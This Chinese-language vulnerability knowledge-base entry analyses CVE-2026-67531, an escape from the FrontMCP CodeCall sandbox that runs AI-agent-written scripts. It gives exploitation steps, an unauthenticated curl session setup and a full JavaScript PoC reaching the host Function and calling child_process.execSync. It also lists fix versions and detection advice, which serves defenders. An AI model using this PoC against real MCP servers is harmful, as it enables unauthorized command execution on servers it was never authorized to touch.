---
id: binary-pwn-sandbox-escape-frontmcp-codecall-zod-proxy-invariant-host-function-rce
title: MCP CodeCall 沙箱逃逸（CVE-2026-67531）：getTool 把宿主 live Zod 实例递进沙箱，_zod 不可配置自有属性 + Proxy 不变量迫使膜交出宿主对象 → _zod.constr.constructor 取宿主 Function → getBuiltinModule(child_process) 执行命令
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: frontmcp-codecall-zod-proxy-invariant-host-function-rce
tags:
- sandbox-escape
- javascript
- nodejs
- mcp
- zod
- proxy
- ai-agent
- rce
- enclave-vm
- cve-2026-67531
cve:
- CVE-2026-67531
affected_versions: '@frontmcp/plugin-codecall < 1.5.7；@enclave-vm/core < 2.15.1'
severity: critical
confidence: high
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-frontmcp-codecall-zod-proxy-invariant-host-function-rce/
draft: false
kb_aliases:
- CVE-2026-67531
- FrontMCP CodeCall 沙箱逃逸
- getTool live Zod 实例
- _zod 不可配置属性
- Proxy 不变量 沙箱逃逸
- AgentScript 沙箱逃逸
- MCP tools/call RCE
---

## 一句话结论

MCP 框架 FrontMCP 的 CodeCall 插件（`@frontmcp/plugin-codecall` ≤ 1.5.6）在 `codecall:execute` 沙箱里通过 `getTool(name)` 把宿主侧「活的」Zod v4 实例（`outputSchema`/`inputSchema`）原样递给模型写的脚本；Zod v4 在实例上挂了不可配置、不可写的自有属性 `_zod`，按 ECMAScript Proxy 不变量，安全膜的 get 陷阱在不可配置自有属性上只能返回目标原值，于是 `outputSchema._zod` 直接拿到宿主对象，再取 `_zod.constr.constructor` 得到宿主 `Function`，`Function('return process')()` + `process.getBuiltinModule('child_process')` 单次 `tools/call` 即可在 MCP 服务进程执行命令（CVE-2026-67531）。

## 原理

- **执行模型**：CodeCall 插件让模型写一段 JavaScript，把找工具/调工具/拿结果编排放进脚本，交给服务端内置的 AgentScript 沙箱（双层 VM + 跨沙箱投影，由 `@enclave-vm/core` 提供）执行；MCP 入口 `POST /`，`initialize` → `Mcp-Session-Id` → `notifications/initialized` → `tools/call`（`name: "codecall:execute"`，`arguments.script`）。
- **两处拦截**：① 静态校验解析源码，命中 `constructor` 直接拒（`IllegalBuiltinAccess`，报 `NO_CONSTRUCTOR_ACCESS` / `DISALLOWED_IDENTIFIER` / `CONSTRUCTOR_ACCESS`）；② 运行时膜（Proxy）在静态被绕过时抛 `Security violation`（如 `Access to 'constructor' is blocked`）。
- **根因**：1.5.6 的 `getTool` 直接 `return { name, description, inputSchema: tool.rawInputSchema, outputSchema: tool.outputSchema }`——两个 schema 都是宿主侧活的 Zod 实例（不是纯 JSON）；1.5.7 改为 `toPlainJson({... getInputJsonSchema(), getOutputJsonSchema()})` 的纯 JSON Schema。
- **Proxy 不变量**：Zod v4 的 schema 实例上 `_zod` 是 own、non-configurable、non-writable、non-enumerable 属性（`Object.defineProperty` 重定义抛 `TypeError: Cannot redefine property: _zod`）。安全膜用 Proxy 包住宿主对象；按 Proxy 不变量，**不可配置自有属性上的 get 必须返回目标原值**，给替身就抛 TypeError。所以膜在 `_zod` 上只能把宿主原对象交出去；而 `constructor` 不在这个限制里（膜可以拦截返回替身），所以 `schema.constructor` 被拒、`schema._zod` 放行。
- **取宿主 Function**：`_zod` 上有 `constr`（宿主 ZodObject 构造器，typeof function），对 `constr` 再取 `constructor`（用 `String.fromCharCode` 动态拼出，绕开 AST 词法层）得到宿主 `Function`。`new raw.constr()` 直接构造会因 `checks` 未定义报错（栈在宿主 `zod/v4/core`），poc 走的是 `raw["constr"][k]` 这条路径。
- **到命令执行**：`HostFunction("return process")()` 得到宿主 `process` → `process.getBuiltinModule("child_process")` → `execSync(...)`；`host.pid` 与服务进程 PID 一致，`cwd` 是服务工作目录。
- **为什么单次 tools/call 可行**：默认 `auth.mode: 'public'`（`anonymousScopes: ['anonymous']`），未配置认证的 MCP 服务器对未授权调用者开放 `codecall:*` 元工具（`codecall:describe/execute/invoke/search`）。
- **修复（1.5.7 + enclave-vm 2.15.1）**：插件不再返回 live Zod（toPlainJson 纯 JSON Schema，`_zod` 变 undefined、`$schema` 是 string），`codecall:invoke` 不再经 getTool 暴露；enclave-vm 2.15.1 拦 `_zod`（`Access to '_zod' is blocked`）并拦截变量拼出的 constructor（CONSTRUCTOR_ACCESS via a variable）。

## 触发条件

- `@frontmcp/plugin-codecall` < 1.5.7（原文 1.5.6），且 `@enclave-vm/core` < 2.15.1（原文 2.15.0）。
- 服务端启用了 CodeCall 插件（`mode: 'codecall_only'` 等），暴露 `codecall:execute` 工具。
- `auth.mode: 'public'`（默认）或攻击者已有可用会话；`tools/call` 未带 `Authorization` 也能打。
- 目标存在任一可被 `getTool(name)` 取到的工具（`codecall:invoke` 元工具或业务工具，只要其 schema 是 Zod object）。
- MCP 会话流程：`initialize` 拿 `Mcp-Session-Id` → `notifications/initialized` → `tools/call`。

## 利用步骤

1. `POST /`（`Content-Type: application/json`，`Accept: application/json, text/event-stream`）发 `initialize`，从响应头取 `Mcp-Session-Id`，再发 `notifications/initialized`（202）。
2. `tools/list` 确认 `codecall:describe/execute/invoke/search` 存在（无 Authorization 头）。
3. 基线：`({})["constructor"]` → `illegal_access`；`String.fromCharCode(...)` 拼 `constructor` 打 `getTool[k]` / `getTool("codecall:invoke").outputSchema[k]` → `Security violation: Access to 'constructor' is blocked`。
4. 绕过：`const raw = getTool("codecall:invoke").outputSchema._zod` → status ok，keys = def,constr,traits,bag,version,deferred,parse,processJSONSchema,run，`typeof raw.constr === "function"`。
5. 取宿主 Function：`raw["constr"][String.fromCharCode(99,111,110,115,116,114,117,99,116,111,114)]`。
6. `HostFunction("return process")()` → `process.getBuiltinModule("child_process")` → `execSync("id -u -n; hostname; ...")`，回显 `{escaped:true, serverPid: 服务 PID, cwd: ...}`。
7. 落盘/外带验证（原文写 `/tmp/<标记>.txt`，属主与服务用户一致）。

## PoC

```javascript
// codecall:execute 的 script（在沙箱里执行）
const k = String.fromCharCode(99,111,110,115,116,114,117,99,116,111,114); // "constructor"
const raw = getTool("codecall:invoke").outputSchema._zod;
const HostFunction = raw["constr"][k];
const host = HostFunction("return process")();
const cp = host.getBuiltinModule("child_process");
const out = cp.execSync("id -u -n; hostname; echo escaped > /tmp/rce_lab.txt").toString();
return { escaped: true, serverPid: host.pid, cwd: host.cwd(), out: out.trim() };
```

```bash
# MCP 会话建立（POST / 根路径，无 Authorization）
curl -sS -D - -o /dev/null -X POST "http://127.0.0.1:3105/" \
  -H 'Content-Type: application/json' -H 'Accept: application/json, text/event-stream' \
  --data-binary '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"lab","version":"0.1.0"}}}'
# 取响应头 Mcp-Session-Id，再 notifications/initialized（202），然后：
# tools/call {"name":"codecall:execute","arguments":{"script":"<上面的 JS>"}}
```

实测回显：`{"status":"ok","result":{"escaped":true,"serverPid":573495,"cwd":"/home/nl/frontmcp","out":"nl\nkali"}}`。

## 变体与关联

- 变体：静态层用 `String.fromCharCode` 拼 `constructor` 绕过 AST 词法；取属性起点不同结果不同——`schema.constructor` 被膜拦，`schema._zod.constr.constructor` 放行（先经 `_zod` 落到宿主对象再取）。
- 变体：`new raw.constr()` 直接构造宿主 ZodObject 失败（`checks` 未定义，栈在宿主 `zod/v4/core`），需再取一层 `constructor`。
- 关联：[[binary-pwn-sandbox-escape-enclave-vm-host-error-prototype-chain]]（同一 `@enclave-vm/core` 的另一个逃逸：宿主 Error cause 原型链，CVE-2026-22686）、[[binary-pwn-sandbox-escape-nodejs-vm-constructor-constructor]]、[[binary-pwn-sandbox-escape-vm2-cross-realm-implicit-call]]、[[binary-pwn-sandbox-escape-mathjs-cos-constructor-host-function-escape]]。
- 边界：1.5.7 起 getTool 返回纯 JSON Schema（`_zod` undefined、`$schema` string），且 `codecall:invoke` 不再可 getTool；enclave-vm 2.15.1 拦 `_zod` 与变量拼的 constructor。两者都未升级时才成立。

## 检测与防御

- 升级：`@frontmcp/plugin-codecall` ≥ 1.5.7（根因修复），`@enclave-vm/core` ≥ 2.15.1（纵深防御）。
- 自查：`node -e "for (const p of ['@frontmcp/plugin-codecall','@enclave-vm/core']) console.log(p, require('./node_modules/'+p+'/package.json').version)"`；或 `cmp.js` 判形态：`typeof outputSchema.$schema === "string"`、`typeof outputSchema._zod === "undefined"` 才是 1.5.7 之后的返回。
- 配置：给 MCP 服务器开认证（不要 `auth.mode: 'public'`）；限制 `codecall:*` 元工具对未授权用户暴露。
- 检测：沙箱脚本出现 `_zod`、`constr`、`String.fromCharCode` 拼 `constructor`、`getBuiltinModule`、`child_process`；服务进程异常拉起子进程/写 /tmp；`codecall:execute` 调用来自匿名会话。
